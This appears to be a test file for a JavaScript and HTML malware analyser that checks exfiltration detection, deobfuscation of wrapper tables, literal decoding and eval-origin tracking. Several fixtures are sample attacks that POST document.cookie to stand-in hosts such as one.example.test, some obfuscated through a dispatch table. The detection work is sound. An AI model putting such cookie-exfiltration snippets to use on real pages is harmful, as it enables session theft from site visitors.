    'cookies → https://one.example.test/report (fetch)', 'cookies → https://two.example.test/report (fetch)',
  ]);
  assert.equal(source.slice(occurrences[0].start, occurrences[0].end), visible);
  assert.equal(occurrences[1].approximate, true);
  assert.match(occurrences[1].snippet, /^fetch\('https:\/\/two\.example\.test\/report'/);
});

test('identical exfiltration calls revealed at different sites remain separate occurrences', () => {
  const source = `const table = { abcde: function(f, u, p) { return f(u, p); } };
    table.abcde(fetch, 'https://one.example.test/report', { method: 'POST', body: document.cookie });
    table.abcde(fetch, 'https://one.example.test/report', { method: 'POST', body: document.cookie });
    fetch('https://one.example.test/report', { method: 'POST', body: document.cookie });`;
  const report = analyze(source);
  const { occurrences } = report.findings.find(({ id }) => id === 'data-exfiltration').evidence;
  assert.equal(occurrences.length, 3);
  assert.equal(occurrences[0].line, 4);
  assert.ok(occurrences.slice(1).every(({ approximate }) => approximate));
  assert.notEqual(occurrences[1].site.start, occurrences[2].site.start);
});

test('a destination resolved during unflattening updates the original exfiltration occurrence', () => {
  const visible = `fetch(table.abcde('https://one.example.test', '/report'), { method: 'POST', body: document.cookie })`;
  const body = `fetch('https://one.example.test/report', { method: 'POST', body: table.abcde(document.cookie, suffix) })`;
  for (const [call, statement] of [[visible, visible], [visible, `table.fghij(tap, ${visible})`], [body, `table.fghij(tap, ${body})`]]) {
    const source = `const table = { abcde: function(a, b) { return a + b; }, fghij: function(f, v) { return f(v); } };
      ${statement};`;
    const { occurrences } = analyze(source).findings.find(({ id }) => id === 'data-exfiltration').evidence;
    assert.equal(occurrences.length, 1, statement);
    assert.equal(occurrences[0].detail, 'cookies → https://one.example.test/report (fetch)');
    assert.equal(source.slice(occurrences[0].start, occurrences[0].end), call);
  }
});

test('alternate SVG script readings do not repeat exfiltration revealed by unflattening', () => {
  const source = `<svg><script>
    const label = "&amp;";
    const table = { abcde: function(f, u, p) { return f(u, p); } };
    table.abcde(fetch, 'https://one.example.test/report', { method: 'POST', body: document.cookie });
  </script></svg>`;
  const { occurrences } = analyze(source).findings.find(({ id }) => id === 'data-exfiltration').evidence;
  assert.equal(occurrences.length, 1);
  assert.equal(occurrences[0].detail, 'cookies → https://one.example.test/report (fetch)');
  assert.equal(occurrences[0].approximate, true);
});

test('rewriting a wrapper does not double its calls to the same destination', () => {
  const url = 'https://one.example.test/report';
  const calls = ['first', 'second'].map((suffix) => `fetch('${url}', { method: 'POST', body: table.fghij(document.cookie, ${suffix}) })`);
  const source = `const table = { abcde: function(f, v) { return f(v); }, fghij: function(a, b) { return a + b; } };
    table.abcde(tap, [${calls.join(', ')}]);`;
  const { occurrences } = analyze(source).findings.find(({ id }) => id === 'data-exfiltration').evidence;
  assert.deepEqual(occurrences.map(({ start, end }) => source.slice(start, end)), calls);
});

test('approximate origins distinguish multiple calls in one extracted or rewritten script', () => {
  const handler = `<button onclick="eval(&quot;console.info(1)&quot;);eval(&quot;console.info(1)&quot;)">Run</button>`;
  const wrapper = 'var t = { abcde: function(f, x) { return f(x); } }; ' +
    't.abcde(eval, "console.info(1)"); t.abcde(eval, "console.info(1)");';
  for (const [source, pass, parentLayer] of [[handler, 0], [wrapper, 1], [`eval(${JSON.stringify(wrapper)})`, 1, 1]]) {
    const { origins } = analyze(source).deobfuscated.layers.at(-1);
    assert.equal(origins.length, 2);
    assert.ok(origins.every((origin) => origin.approximate && origin.site.pass === pass && origin.parentLayer === parentLayer));
    assert.notEqual(origins[0].site.start, origins[1].site.start);
  }
});

test('identical scripts in an encoded srcdoc retain separate approximate origins', () => {
  const script = '&lt;script&gt;eval(&quot;console.info(1)&quot;)&lt;/script&gt;';
  const [layer] = analyze(`<iframe srcdoc="${script}${script}"></iframe>`).deobfuscated.layers;
  assert.deepEqual(layer.origins.map(({ site }) => site.script), [1, 2]);
  assert.ok(layer.origins.every(({ approximate }) => approximate));
});

test('the origin limit does not consume the budget for distinct decoded layers', () => {
  const repeated = 'eval("console.info(1)");\n';
  const source = repeated.repeat(1001) + 'eval("console.info(2)");';
  const report = analyze(source);
  assert.equal(report.deobfuscated.layers.length, 2);
  assert.equal(report.deobfuscated.layers[0].origins.length, 1000);
  assert.equal(report.deobfuscated.layers[1].origins[0].line, 1002);
  assert.match(report.verdict.reasons.join(), /origin limit/);
});

test('identical decoded code keeps distinct source origins and a shared layer ID', () => {
  const payload = JSON.stringify('fetch("https://metrics.example.test/ping")');
  const first = `eval(${payload})`;
  const second = `setTimeout(${payload}, 0)`;
  const source = `<script>${first}; ${second};</script>\n<script>${first};</script>`;
  const report = analyze(source);
  const [layer] = report.deobfuscated.layers;
  assert.equal(report.deobfuscated.layers.length, 1);
  assert.deepEqual(layer.origins.map(({ via, line, start, end }) => [via, line, source.slice(start, end)]), [
    ['eval', 1, first], ['setTimeout', 1, second], ['eval', 2, first],
  ]);
  const [finding] = report.findings.find(({ id }) => id === 'network-request').evidence.occurrences;
  assert.equal(finding.layerId, layer.id);
});

test('nested layers retain their call sites in the original parent layer', () => {
  const payload = `eval("console.info('ready')")`;
  const parent = `${payload};\n${payload};`;
  const outer = `eval(${JSON.stringify(parent)})`;
  const [layer, nested] = analyze(`${outer};\n${outer};`).deobfuscated.layers;
  assert.equal(layer.origins.length, 2);
  assert.equal(nested.depth, 2);
  assert.deepEqual(nested.origins.map(({ parentLayer, start, end }) => [
    parentLayer, start, layer.originalCode.slice(start, end),
  ]), [[layer.id, 0, payload], [layer.id, payload.length + 2, payload]]);
});

test('literal decoders preserve encoding and offsets and share output limits', () => {
  const source = '["48656c6c6f","%E2%82%AC","SGVsbG8","SGVsbG8_","YSgp"]';
  const { decodedStrings } = decodeStaticStrings(source);
  assert.deepEqual(decodedStrings.map(i => [i.encoding, i.decoded]), [
    ['hex', 'Hello'], ['percent', '€'], ['base64', 'Hello'], ['base64url', 'Hello?'], ['base64', 'a()'],
  ]);
  for (const { location, value } of decodedStrings) assert.equal(source.slice(location.start, location.end), value);
  assert.deepEqual(decodeStaticStrings('"fffe0102";"%00%01";"ordinarywords"').decodedStrings, []);
  assert.match(decodeStaticStrings('"' + '41'.repeat(262145) + '"').diagnostics.join(), /256 KiB/);
});

test('standalone formatting preserves classic scripts in the library and worker', async () => {
  for (const code of ['await(x);', 'window.await = eval; await(payload)', 'const x=;']) {
    assert.equal(await beautify(code), code);
    const result = await formatInWorker({ code, layers: [] }, 'source');
    assert.equal(result.stopped, false);
    assert.equal(result.deobfuscated.code, code);
  }
});

test('source formatting changes only complete inline JavaScript', async () => {
  const page = '<p> A   B </p><script type="application/json">{"x":1}</script><script>const x={a:1}</script><script>await(x);</script>';
  assert.equal(await beautify(page), page.replace('const x={a:1}', 'const x = { a: 1 };'));
  for (const source of ['<script>let a=1', '<textarea><script>x=1</script></textarea>', '<?php echo "a"; ?><script>x=1</script>']) {
    assert.equal(await beautify(source), source);
  }
});

test('worker returns updated ranges for scripts extracted from PHP', async () => {
  const { deobfuscated } = analyze('<?php echo "hi"; ?><script>const x={a:1}</script><script>const y={b:2}</script>');
  const result = await formatInWorker(deobfuscated, 'html');
  assert.equal(result.stopped, false);
  assert.deepEqual(result.deobfuscated, await formatReadable(deobfuscated, 'html'));
  const { code, scripts } = result.deobfuscated;
  assert.deepEqual(scripts.map(s => code.slice(s.start, s.end)), ['const x = { a: 1 };', 'const y = { b: 2 };']);
});

test('short literals do not consume the opening quote of the next candidate', () => {
  const source = '"a"; x="SGVsbG8="; y=""; z="48656c6c6f"';
  const { decodedStrings } = decodeStaticStrings(source);
  assert.deepEqual(decodedStrings.map(item => item.decoded), ['Hello', 'Hello']);
  for (const item of decodedStrings) assert.equal(source.slice(item.location.start, item.location.end), item.value);
});

test('hex and Base64 candidates share the aggregate byte budget', () => {
  const base64 = Buffer.alloc(256 * 1024, 65).toString('base64');
  const source = JSON.stringify([base64, base64, base64, '41414141', base64]);
  const result = decodeStaticStrings(source);
  assert.deepEqual(result.decodedStrings.map(item => item.encoding), ['base64', 'base64', 'base64', 'hex']);
  assert.match(result.diagnostics.join(), /aggregate decoded limit/);
});

test('a single numeric Array argument is a length, not character data', () => {
  for (const expr of ['String.fromCharCode(...Array(97))', 'String.fromCodePoint.apply(null,new Array(97))',
    'new TextDecoder().decode(new Uint8Array(Array(97)))']) {
    const report = analyze(`eval(${expr})`);
    assert.deepEqual(report.deobfuscated.layers, [], expr);
    assert.equal(report.verdict.confidence, 'medium');
  }
  assert.equal(analyze('eval(String.fromCodePoint.name)').deobfuscated.layers[0].code, 'fromCodePoint');
});

test('unresolved string concatenations in timers lower confidence, callbacks do not', () => {
  for (const text of ['setTimeout("show(" + value + ")", 0)', 'setInterval(value + "()", 1)']) {
    const report = analyze(text);
    assert.equal(report.verdict.confidence, 'medium');
    assert.match(report.metadata.diagnostics.join(), /resolved statically/);
  }
  assert.equal(analyze('setTimeout(callback, 0); setInterval(() => f("x"), 1)').verdict.confidence, 'high');
});
